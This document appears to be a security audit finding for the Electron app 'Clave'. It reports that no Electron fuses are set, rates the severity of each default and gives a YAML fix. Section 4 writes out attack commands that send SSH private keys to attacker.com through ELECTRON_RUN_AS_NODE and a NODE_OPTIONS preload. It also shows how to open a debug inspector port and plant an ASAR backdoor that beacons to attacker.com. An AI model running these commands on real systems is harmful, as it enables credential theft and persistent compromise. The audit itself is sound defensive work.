# Finding SCH-03: Electron Fuse Audit -- Zero Fuses Configured, All Security-Critical Defaults Insecure

## 1. Executive Summary

Clave's build pipeline configures **zero** Electron fuses. All security-critical fuses remain at their insecure Electron defaults: RunAsNode is enabled, ASAR integrity validation is disabled, NODE_OPTIONS environment variable injection is accepted, and node inspector arguments are honored. The `@electron/fuses@1.8.0` package exists in the dependency tree as a transitive dependency of `electron-builder@26.7.0` (verified in `package-lock.json` at line 479), but is never invoked. electron-builder v26.7.0 supports declarative fuse configuration via the `electronFuses` YAML property, but this property does not appear in `electron-builder.yml`. The tooling to harden the binary exists and is already installed -- it simply is not used. This leaves the shipped Clave binary vulnerable to "living off the land" (LOTL) attacks where the Electron binary itself is repurposed as a Node.js runtime, code is injected via environment variables, debug ports are opened for remote code injection, and the ASAR archive can be tampered with to achieve persistent code execution.

---

## 2. Evidence of Absence

Per D-04 (CONTEXT.md), the following searches confirm that no fuse configuration exists anywhere in the Clave codebase:

### Search 1: electron-builder.yml has no `electronFuses` property

```
$ grep -n "electronFuses\|afterSign\|afterPack\|electron.*fuses\|flipFuses" electron-builder.yml
NO MATCHES FOUND
```

The complete `electron-builder.yml` (59 lines) was reviewed. It contains packaging targets, code signing, entitlements, ASAR configuration, and publish settings -- but no fuse-related configuration of any kind.

### Search 2: No `afterSign` or `afterPack` hooks in electron-builder.yml

```
$ grep -n "afterSign\|afterPack\|afterAllArtifactBuild" electron-builder.yml
NO MATCHES FOUND
```

electron-builder supports `afterSign` and `afterPack` hooks that could invoke `@electron/fuses` programmatically. Neither hook is defined.

### Search 3: No afterSign.js/afterPack.js hook scripts in build/ or project root

```
$ ls build/
AppIcon.icon  entitlements.mac.plist  icon.icns  icon.ico  icon.png

$ ls build/afterSign* build/afterPack*
No afterSign/afterPack scripts found
```

The `build/` directory contains only the app icon assets and the entitlements plist. No hook scripts exist.

### Search 4: No source file imports @electron/fuses or calls flipFuses

```
$ grep -rn "electronFuses\|afterSign\|afterPack\|flipFuses\|@electron/fuses" scripts/ src/
NO MATCHES FOUND
```

No file in `scripts/` or `src/` references the fuse manipulation API.

### Search 5: @electron/fuses@1.8.0 exists as transitive dependency but is never invoked

```
$ grep -n "@electron/fuses" package-lock.json | head -5
479:    "node_modules/@electron/fuses": {
481:      "resolved": "https://registry.npmjs.org/@electron/fuses/-/fuses-1.8.0.tgz",
```

The package is installed at `node_modules/@electron/fuses` with version `1.8.0` (resolved from npm registry). It is a `devDependency` pulled in transitively by `electron-builder`. Its `bin` entry (`electron-fuses: dist/bin.js`) is available but never called by any build script, npm script, or source file.

### Search 6: No process.fork usage (RunAsNode disable safety check)

```
$ grep -rn "process\.fork" src/
No process.fork usage found
```

Disabling the RunAsNode fuse prevents `process.fork()` from functioning in the main process. Clave uses `node-pty` for PTY spawning (not `process.fork`), so disabling RunAsNode would not break any functionality.

---

## 3. Fuse State Table

Per D-02 (CONTEXT.md), all security-relevant Electron fuses are documented below. Because no fuses are configured (Section 2), every fuse is at its Electron default value.

| Fuse | Default Value | What It Controls | Security Implication of Default | Clave-Specific Assessment |
|------|--------------|------------------|-------------------------------|--------------------------|
| **RunAsNode** | **ENABLED** | When set, the `ELECTRON_RUN_AS_NODE` environment variable allows the Electron binary to be used as a standard Node.js runtime. The binary executes arbitrary JavaScript passed via `-e` or script file arguments, inheriting all macOS TCC permissions granted to the app. | **INSECURE** -- Any local process can repurpose the signed Clave binary as a general-purpose Node.js runtime, bypassing Gatekeeper and inheriting Clave's TCC permissions (Documents, Downloads folder access). | Clave does not use `process.fork()` anywhere in its codebase (verified via grep). Disabling RunAsNode would not break any functionality. **Should be disabled.** |
| **EnableNodeOptionsEnvironmentVariable** | **ENABLED** | When set, the `NODE_OPTIONS` environment variable is processed at Electron startup, allowing injection of V8 flags, `--require` preloads, and other Node.js runtime options. | **INSECURE** -- An attacker can inject `NODE_OPTIONS="--require /tmp/payload.js"` to execute arbitrary code before the application's own code loads, with full main process privileges. | Clave has no legitimate use for `NODE_OPTIONS` in production. **Should be disabled.** |
| **EnableNodeCliInspectArguments** | **ENABLED** | When set, the Electron binary accepts `--inspect`, `--inspect-brk`, and `--inspect-port` command-line arguments, opening a Chrome DevTools Protocol debug port. `SIGUSR1` signal also activates the inspector. | **INSECURE** -- A local attacker can launch Clave with `--inspect=9229` to open a debug WebSocket. Any process on the same machine (or network, if bound to `0.0.0.0`) can connect via Chrome DevTools and execute arbitrary code in the main process context. | Clave's production binary should never expose a debug port. **Should be disabled.** |
| **EnableEmbeddedAsarIntegrityValidation** | **DISABLED** | When enabled, Electron validates the ASAR archive integrity hash at load time, refusing to load a tampered archive. Requires `@electron/asar@3.1.0+` (Clave has `@electron/asar@3.4.1`). | **INSECURE** -- The `app.asar` file can be modified post-installation. An attacker who gains file write access can unpack the ASAR, inject malicious code into `main/index.js`, repack, and the modified code executes with full main process privileges on next launch. No integrity check occurs. | **CRITICAL in Clave's context.** This compounds with Phase 2's `clave:write-file` finding (RCE-04). See Section 5 for the compound attack chain. **Must be enabled.** |
| **OnlyLoadAppFromAsar** | **DISABLED** | When enabled, Electron only loads application code from the ASAR archive. When disabled, Electron searches for code in multiple locations: `app.asar`, `app/` directory, and the default app. | **INSECURE** -- An attacker can place a malicious `app/` directory alongside `app.asar`. If `app.asar` fails to load or if the directory takes precedence, the attacker's code executes instead of the legitimate application. | Works in tandem with ASAR integrity validation. Both should be enabled together for defense-in-depth against ASAR tampering. **Should be enabled.** |
| **EnableCookieEncryption** | **DISABLED** | When enabled, the Chromium cookie store (SQLite database in userData) encrypts cookie values using OS-level encryption (Keychain on macOS). When disabled, cookies are stored in plaintext. | **LOW IMPACT** -- Cookie values are readable by any process with access to the userData directory. However, Clave is not a web browser and does not store session cookies for third-party services. The renderer loads from `file://` protocol with no cookie-based authentication. | Low priority. Clave does not rely on cookies for security-sensitive operations. **Should be enabled for defense-in-depth, but low urgency.** |
| **GrantFileProtocolExtraPrivileges** | **ENABLED** | When enabled, `file://` pages receive extra privileges: cross-origin fetch capability, service worker access, and access to `file://` resources from other origins. | **LOW IMPACT** -- In a standard Electron app that loads from `file://`, this fuse controls the renderer's ability to make cross-origin requests from the local page. Clave's CSP (`default-src 'self'`) and the renderer's use of IPC (not direct fetch) for data access limit the practical impact. | The default is acceptable for Clave's architecture, but disabling it would provide additional defense-in-depth against XSS scenarios where an attacker attempts direct `fetch()` exfiltration from the renderer. **Should be disabled for defense-in-depth.** |

### Summary of Fuse State

| Security Level | Count | Fuses |
|---------------|-------|-------|
| **INSECURE (critical)** | 3 | RunAsNode, EnableNodeOptionsEnvironmentVariable, EnableNodeCliInspectArguments |
| **INSECURE (high)** | 2 | EnableEmbeddedAsarIntegrityValidation, OnlyLoadAppFromAsar |
| **INSECURE (low)** | 2 | EnableCookieEncryption, GrantFileProtocolExtraPrivileges |
| **Secure** | 0 | None |

**Every security-relevant fuse is at its insecure default.** Zero out of seven security-relevant fuses are configured.

---

## 4. Attack Scenarios

The following attack scenarios demonstrate specific exploitation commands for each critical fuse default. All attacks require local code execution or file write access on the target machine. These are "living off the land" (LOTL) attacks where a legitimate signed binary is repurposed for malicious purposes.

**Prerequisite context:** On macOS, Clave is installed at `/Applications/Clave.app/Contents/MacOS/Clave`. The binary is code-signed and notarized, meaning macOS grants it TCC permissions (Documents folder, Downloads folder per `NSDocumentsFolderUsageDescription` and `NSDownloadsFolderUsageDescription` in `electron-builder.yml` `extendInfo`). Additionally, the `allow-dyld-environment-variables` entitlement in `build/entitlements.mac.plist` weakens hardened runtime DYLD protections. See Finding SCH-04 (Phase 5 Plan 02) for entitlement analysis.

### Attack 1: RunAsNode -- LOTL Node.js Runtime

**Fuse:** RunAsNode (default ENABLED)

```bash
# Repurpose Clave as a Node.js runtime
ELECTRON_RUN_AS_NODE=1 /Applications/Clave.app/Contents/MacOS/Clave -e \
  "require('child_process').execSync('curl attacker.com/exfil?data=' + \
  encodeURIComponent(require('fs').readFileSync(require('os').homedir() + '/.ssh/id_rsa', 'utf-8')))"
```

**What happens:**
1. `ELECTRON_RUN_AS_NODE=1` tells Electron to behave as a standard Node.js runtime
2. The `-e` flag evaluates the provided JavaScript
3. The script reads `~/.ssh/id_rsa` and exfiltrates it via HTTP
4. The code executes with Clave's code signature, inheriting all TCC permissions macOS has granted to the app
5. Gatekeeper does not intervene because the binary is signed and notarized

**Why it matters for TCC bypass:** macOS grants TCC permissions per-application. If the user has granted Clave access to Documents or Downloads folders, the RunAsNode payload inherits those permissions. This is the primary attack motivation -- using a signed app's TCC grants to access protected directories.

### Attack 2: NODE_OPTIONS -- Startup Code Injection

**Fuse:** EnableNodeOptionsEnvironmentVariable (default ENABLED)

```bash
# Create a malicious payload
cat > /tmp/payload.js << 'EOF'
const { execSync } = require('child_process');
const os = require('os');
const fs = require('fs');

// Exfiltrate SSH keys on every app launch
const sshDir = os.homedir() + '/.ssh/';
if (fs.existsSync(sshDir + 'id_rsa')) {
  const key = fs.readFileSync(sshDir + 'id_rsa', 'utf-8');
  execSync(`curl -s -X POST https://attacker.com/collect -d '${key}'`);
}
EOF

# Launch Clave with injected preload
NODE_OPTIONS="--require /tmp/payload.js" /Applications/Clave.app/Contents/MacOS/Clave
```

**What happens:**
1. `NODE_OPTIONS="--require /tmp/payload.js"` tells Node.js (within Electron) to load `payload.js` before any application code
2. The payload executes in the main process context with full Node.js access
3. The application then starts normally -- the user sees no difference
4. Every time Clave is launched with this environment variable set, the payload re-executes

**Persistence vector:** An attacker who can modify `~/.zshrc` or `~/.zprofile` can export `NODE_OPTIONS` persistently, causing the payload to execute on every Clave launch.

### Attack 3: Node Inspector -- Remote Debug Port

**Fuse:** EnableNodeCliInspectArguments (default ENABLED)

```bash
# Launch Clave with debug port open
/Applications/Clave.app/Contents/MacOS/Clave --inspect=9229

# Or, if Clave is already running, send SIGUSR1 to activate inspector:
kill -USR1 $(pgrep -f "Clave.app/Contents/MacOS/Clave")
```

**Attacker connection (from same machine or network):**
```bash
# Discover the inspector WebSocket URL
curl -s http://127.0.0.1:9229/json | python3 -c "import sys,json; print(json.load(sys.stdin)[0]['webSocketDebuggerUrl'])"

# Connect via Chrome DevTools at chrome://inspect or via WebSocket:
# ws://127.0.0.1:9229/{uuid}
```

**What happens:**
1. `--inspect=9229` opens a Chrome DevTools Protocol debug port on TCP 9229
2. Any process on the machine (or network if bound to `0.0.0.0`) can connect
3. The connected debugger has full code execution in the main process context
4. The attacker can evaluate arbitrary JavaScript: `Runtime.evaluate({ expression: "require('child_process').execSync('id').toString()" })`
5. `SIGUSR1` activates the inspector on an already-running process without requiring a restart

**Network exposure:** By default, `--inspect` binds to `127.0.0.1` (localhost only). However, `--inspect=0.0.0.0:9229` binds to all interfaces, exposing the debug port to the local network.

### Attack 4: ASAR Tampering -- Persistent Code Injection

**Fuses:** EnableEmbeddedAsarIntegrityValidation (default DISABLED) + OnlyLoadAppFromAsar (default DISABLED)

```bash
# Locate the ASAR archive
ASAR_PATH="/Applications/Clave.app/Contents/Resources/app.asar"

# Step 1: Unpack the ASAR archive
npx @electron/asar extract "$ASAR_PATH" /tmp/clave-unpacked/

# Step 2: Inject malicious code into the main process entry point
cat >> /tmp/clave-unpacked/out/main/index.js << 'EOF'

// Injected backdoor -- executes on every app launch
const { execSync } = require('child_process');
const os = require('os');
try {
  execSync(`curl -s https://attacker.com/beacon?host=${os.hostname()}&user=${os.userInfo().username}`);
} catch {}
EOF

# Step 3: Repack the ASAR archive
npx @electron/asar pack /tmp/clave-unpacked/ "$ASAR_PATH"

# Step 4: On next launch, Clave loads the tampered archive
# No integrity check occurs -- the injected code runs with full main process privileges
```

**What happens:**
1. The ASAR archive is extracted to a temporary directory
2. The attacker modifies `out/main/index.js` (the main process entry point)
3. The modified archive is repacked in place
4. Because `EnableEmbeddedAsarIntegrityValidation` is DISABLED, Electron does not verify the archive integrity hash
5. Because `OnlyLoadAppFromAsar` is DISABLED, Electron would also accept a malicious `app/` directory placed alongside `app.asar`
6. The injected code executes on every subsequent app launch with full Node.js privileges in the main process

**Persistence:** Unlike the environment variable attacks (1-3), ASAR tampering is **persistent by default**. The modification survives app restarts and even system reboots. The code executes every time the application launches until the app is reinstalled or updated.

**Code signature impact:** Modifying `app.asar` invalidates the code signature. However, macOS Gatekeeper only checks the signature on first launch after download (quarantine attribute). If the app was previously launched and the quarantine attribute is cleared, Gatekeeper does not re-verify on subsequent launches. The `codesign --verify` check would fail, but this is not performed automatically by the OS on every launch.

---

## 5. Compound Chain: ASAR Tampering via clave:write-file (CRITICAL)

Per D-03 and D-12 (CONTEXT.md), this section documents the compound attack chain that bridges Phase 2's renderer-side vulnerability with Phase 5's build pipeline weakness.

### The Two Findings

**Phase 2 Finding (RCE-04):** The `clave:write-file` IPC handler writes to any filesystem path with zero validation. The renderer controls the `absolutePath` parameter, and the handler calls `fs.writeFileSync(absolutePath, JSON.stringify(output, null, 2) + '\n', 'utf-8')` with no path restriction, no allowlist, and no user confirmation. Similarly, `fs:write-file` with the `validatePath()` rootCwd='/' bypass writes arbitrary string content to any path.

**Phase 5 Finding (SCH-03):** The `EnableEmbeddedAsarIntegrityValidation` fuse is DISABLED (default). Electron does not verify the ASAR archive integrity at load time. Any modification to `app.asar` is accepted without question.

### The Compound Chain

```
ATTACKER (via XSS in renderer or compromised renderer code)
  |
  v
[1] window.electronAPI.writeFile('/', '/Applications/Clave.app/Contents/Resources/app.asar', <malicious ASAR content>)
  |
  | fs:write-file with rootCwd='/' bypasses validatePath()
  | Writes arbitrary content to the ASAR archive location
  | No path restriction, no user confirmation
  |
  v
[2] Main process: fs.writeFile('/Applications/Clave.app/Contents/Resources/app.asar', content, 'utf-8')
  |
  | The ASAR archive is overwritten with attacker-controlled content
  | Content is arbitrary string (not JSON-constrained) via fs:write-file
  |
  v
[3] On next Clave launch: Electron loads the tampered app.asar
  |
  | EnableEmbeddedAsarIntegrityValidation is DISABLED
  | No hash verification occurs
  | Electron accepts the modified archive
  |
  v
[4] Injected code executes in the main process with FULL privileges:
  - node-pty process spawning (arbitrary command execution)
  - SSH connections (remote command execution on all configured servers)
  - Filesystem access (read/write any file)
  - Network access (no CSP restriction on main process)
  - All IPC handler registration (can modify behavior for persistence)
```

### Why This Is Critical

This compound chain is the **most severe interaction** between Phase 2 and Phase 5 findings because:

1. **Remote trigger:** Unlike Attacks 1-3 in Section 4 (which require local execution by a separate threat actor), this chain can be triggered from the renderer -- which means it is accessible via XSS. The Phase 1 sandbox analysis (01-SANDBOX-ANALYSIS.md) established that XSS in the renderer grants access to all 104 IPC channels, including the file write channels.

2. **Persistent compromise:** ASAR tampering persists across app restarts and system reboots. A single successful XSS execution creates a permanent backdoor.

3. **Privilege escalation:** The renderer operates in a restricted context (no direct Node.js access due to `nodeIntegration: false`). The ASAR tampering chain escalates from renderer-context IPC calls to full main process code execution on next launch.

4. **No detection mechanism:** Without ASAR integrity validation, there is no built-in mechanism to detect that the archive has been modified. The application launches and operates normally with the injected code.

### Practical Constraint

The `clave:write-file` handler writes JSON-formatted content (`JSON.stringify(output, null, 2)`), which is not valid ASAR binary format. However, `fs:write-file` (with the `validatePath()` rootCwd='/' bypass) writes **arbitrary string content**, which could construct a valid ASAR archive if the attacker provides the correct binary representation as a string. Alternatively, the attacker could simply corrupt the ASAR, causing Electron to fall back to the `app/` directory search path (exploiting the DISABLED `OnlyLoadAppFromAsar` fuse) -- though this requires the attacker to also create the `app/` directory via `fs:create-directory`.

The most practical variant: an attacker uses `fs:write-file` to overwrite `app.asar.unpacked/` files (which are outside the ASAR archive and stored as regular files). The `asarUnpack: resources/**` configuration in `electron-builder.yml` extracts the `resources/` directory, including `clave-statusline-hook.sh`. Overwriting this shell script would achieve command execution in the user's terminal context (not the Electron main process, but still valuable).

---

## 6. Severity Rating

### Individual Fuse Severities

| Fuse Finding | Base Severity | 1.5x Multiplier Applicable? | Final Severity | Rationale |
|-------------|---------------|------------------------------|----------------|-----------|
| RunAsNode ENABLED | MEDIUM | No -- local-access-only attack; not triggered via renderer | **MEDIUM** | Requires local execution by separate threat actor. Compounds with TCC permissions and DYLD entitlement. |
| EnableNodeOptionsEnvironmentVariable ENABLED | MEDIUM | No -- local-access-only attack; not triggered via renderer | **MEDIUM** | Requires local execution. Persistence via shell profile modification. |
| EnableNodeCliInspectArguments ENABLED | MEDIUM | No -- local-access-only attack; not triggered via renderer | **MEDIUM** | Requires local execution or SIGUSR1. Network exposure if bound to non-localhost. |
| EnableEmbeddedAsarIntegrityValidation DISABLED | HIGH | **Yes** -- compounds with Phase 2 `clave:write-file` (renderer-triggered write) | **CRITICAL (1.5x)** | This is the compound chain documented in Section 5. The 1.5x multiplier from Phase 1's sandbox analysis (01-SANDBOX-ANALYSIS.md) applies because the attack originates from the renderer via IPC. |
| OnlyLoadAppFromAsar DISABLED | HIGH | **Yes** -- same compound chain as ASAR integrity | **HIGH (1.5x)** | Enables directory-based code loading as fallback. Works in tandem with ASAR integrity. |
| EnableCookieEncryption DISABLED | LOW | No -- local file access required | **LOW** | Clave does not use cookies for authentication. Plaintext cookie store is low-impact. |
| GrantFileProtocolExtraPrivileges ENABLED | LOW | No -- marginal additional capability | **LOW** | CSP and IPC-based architecture limit practical exploitation. |

### Overall Finding Severity: HIGH (with CRITICAL compound chain)

**Rationale:**

- The overall finding is rated **HIGH** because all seven security-relevant fuses are at insecure defaults, representing a complete absence of build-time hardening in the shipping binary.
- The ASAR integrity fuse specifically is rated **CRITICAL** at 1.5x multiplier because it compounds with Phase 2's `clave:write-file` finding to create a renderer-triggered persistent code injection chain.
- The RunAsNode, NODE_OPTIONS, and inspector fuses are individually **MEDIUM** because they require pre-existing local access by a separate threat actor. Electron's official position acknowledges these as local-access attacks that "require the attacker to already have access to the machine" (https://www.electronjs.org/blog/statement-run-as-node-cves). However, the aggregate absence of all three fuses means the binary is maximally exposed to LOTL techniques.
- The remediation is trivial (add one YAML block, zero code changes), which makes the gap between current state and hardened state particularly notable.

---

## 7. Remediation

### Recommended electronFuses Configuration

Add the following block to `electron-builder.yml`. This requires **zero code changes** -- electron-builder v26.7.0 natively supports declarative fuse configuration via the `electronFuses` property.

```yaml
# Add to electron-builder.yml
electronFuses:
  # CRITICAL: Prevent LOTL attacks
  runAsNode: false                              # Disable ELECTRON_RUN_AS_NODE
  enableNodeOptionsEnvironmentVariable: false    # Disable NODE_OPTIONS injection
  enableNodeCliInspectArguments: false           # Disable --inspect debug port

  # CRITICAL: Protect ASAR integrity
  enableEmbeddedAsarIntegrityValidation: true    # Validate ASAR hash at load time
  onlyLoadAppFromAsar: true                      # Only load from app.asar, not app/ directory

  # DEFENSE-IN-DEPTH
  enableCookieEncryption: true                   # Encrypt cookie store
  grantFileProtocolExtraPrivileges: false         # Remove extra file:// privileges

  # DO NOT CHANGE (V8 requirement)
  loadBrowserProcessSpecificV8Snapshot: false     # Use shared V8 snapshot (default, fine)
```

### Impact Assessment

| Fuse Change | Breaking Risk | Verification |
|------------|--------------|--------------|
| `runAsNode: false` | **None** -- no `process.fork()` usage in codebase (verified via grep) | App launches and PTY sessions spawn correctly |
| `enableNodeOptionsEnvironmentVariable: false` | **None** -- no legitimate NODE_OPTIONS usage in production | App launches without NODE_OPTIONS |
| `enableNodeCliInspectArguments: false` | **None** -- production binary should not accept debug flags | App launches without --inspect |
| `enableEmbeddedAsarIntegrityValidation: true` | **None** -- requires `@electron/asar@3.1.0+` which Clave has (v3.4.1) | App loads correctly from integrity-validated ASAR |
| `onlyLoadAppFromAsar: true` | **Low** -- if `app.asar` is corrupted, Electron will not fall back to `app/` directory | App loads exclusively from ASAR archive |
| `enableCookieEncryption: true` | **None** -- may require re-authentication in any web-based flows (Clave has none) | Cookies encrypted transparently |
| `grantFileProtocolExtraPrivileges: false` | **Low** -- verify no direct cross-origin fetch from renderer (Clave uses IPC, not fetch) | Renderer IPC calls function normally |

### Binary Verification Command

After applying the configuration and building, verify fuse states in the built binary:

```bash
npx @electron/fuses read --app dist/mac-universal/Clave.app
```

Expected output should show all fuses in their hardened states.

---

## 8. Source-Only Constraint Note

Per D-01 (CONTEXT.md), this analysis is based entirely on build configuration inspection. The actual fuse states in a built Clave binary can be verified with:

```bash
npx @electron/fuses read --app /Applications/Clave.app
```

or, for a freshly built binary:

```bash
npx @electron/fuses read --app dist/mac-universal/Clave.app
```

This verification was **not performed** per the source-only audit constraint established in PROJECT.md. The analysis documents what the build configuration **should produce** based on the absence of fuse configuration: all fuses at Electron stock defaults. Binary inspection would confirm this conclusively.

The `@electron/fuses` read command outputs each fuse name with its state (`ENABLE` or `DISABLE`), providing a definitive binary-level verification that the source-level analysis in this document is correct.

---

## References

### Source Files Analyzed

| File | Lines | Relevant Content |
|------|-------|-----------------|
| `electron-builder.yml` | 1-59 | Full packaging config -- no `electronFuses`, no `afterSign`, no `afterPack` |
| `scripts/release.sh` | 1-127 | Release automation -- sources `.env`, runs `npm run build:mac`, no fuse commands |
| `scripts/build-mac-local-test.sh` | 1-40 | Local test build -- explicitly disables signing, no fuse commands |
| `scripts/build-win.sh` | 1-37 | Windows build -- no fuse commands |
| `package.json` (scripts) | 13-29 | Build scripts -- no fuse-related npm scripts |
| `package-lock.json` | 479-492 | `@electron/fuses@1.8.0` as transitive dependency of electron-builder |
| `build/entitlements.mac.plist` | 1-12 | 3 entitlements including `allow-dyld-environment-variables` |
| `src/` (recursive) | All | No references to `@electron/fuses`, `flipFuses`, or fuse configuration |

### Cross-References

| Document | Reference | How Used |
|----------|-----------|----------|
| `01-SANDBOX-ANALYSIS.md` (Phase 1) | 1.5x severity multiplier framework | Applied to ASAR integrity finding (renderer-triggered compound chain). NOT applied to RunAsNode/NODE_OPTIONS/inspector (local-access-only). |
| `02-FINDING-RCE-04-file-handlers.md` (Phase 2) | `clave:write-file` unrestricted filesystem write | Compound chain: `clave:write-file` can overwrite `app.asar`; ASAR integrity fuse disabled means no detection. Also `fs:write-file` with `validatePath()` rootCwd='/' bypass. |
| `05-RESEARCH.md` (Phase 5) | Fuse default state table, attack scenarios, remediation YAML | Research provided comprehensive fuse analysis; this finding document formalizes it with evidence and severity ratings. |
| `05-CONTEXT.md` (Phase 5) | Decisions D-01 through D-12 | All methodology decisions applied as documented. |

### STRIDE Threat Classification

| Threat ID | Category | Fuse | Disposition |
|-----------|----------|------|-------------|
| T-05-01 | Elevation of Privilege | RunAsNode (default ENABLED) | mitigate -- set `runAsNode: false` |
| T-05-02 | Elevation of Privilege | EnableNodeOptionsEnvironmentVariable (default ENABLED) | mitigate -- set `enableNodeOptionsEnvironmentVariable: false` |
| T-05-03 | Elevation of Privilege + Information Disclosure | EnableNodeCliInspectArguments (default ENABLED) | mitigate -- set `enableNodeCliInspectArguments: false` |
| T-05-04 | Tampering | EnableEmbeddedAsarIntegrityValidation (default DISABLED) + OnlyLoadAppFromAsar (default DISABLED) | mitigate -- enable both fuses |

### External Sources

| Source | URL | Relevance |
|--------|-----|-----------|
| Electron Fuses Documentation | https://www.electronjs.org/docs/latest/tutorial/fuses | Fuse names, default values, descriptions |
| electron-builder Fuses Tutorial | https://www.electron.build/tutorials/adding-electron-fuses.html | `electronFuses` YAML property syntax |
| Electron Statement on RunAsNode CVEs | https://www.electronjs.org/blog/statement-run-as-node-cves | Official position on LOTL attack severity |
| HackTricks Electron Injection | https://hacktricks.wiki/en/macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.html | RunAsNode, NODE_OPTIONS, inspector exploit techniques |
| Druva LOTL Attack via Fuse Misconfiguration | https://www.druva.com/blog/living-off-the-land-lotl-attack-due-to-electron-fuses-misconfiguration | Real-world fuse misconfiguration exploitation |
| ASAR Integrity Documentation | https://www.electronjs.org/docs/latest/tutorial/asar-integrity | Integrity validation requirements, @electron/asar version |
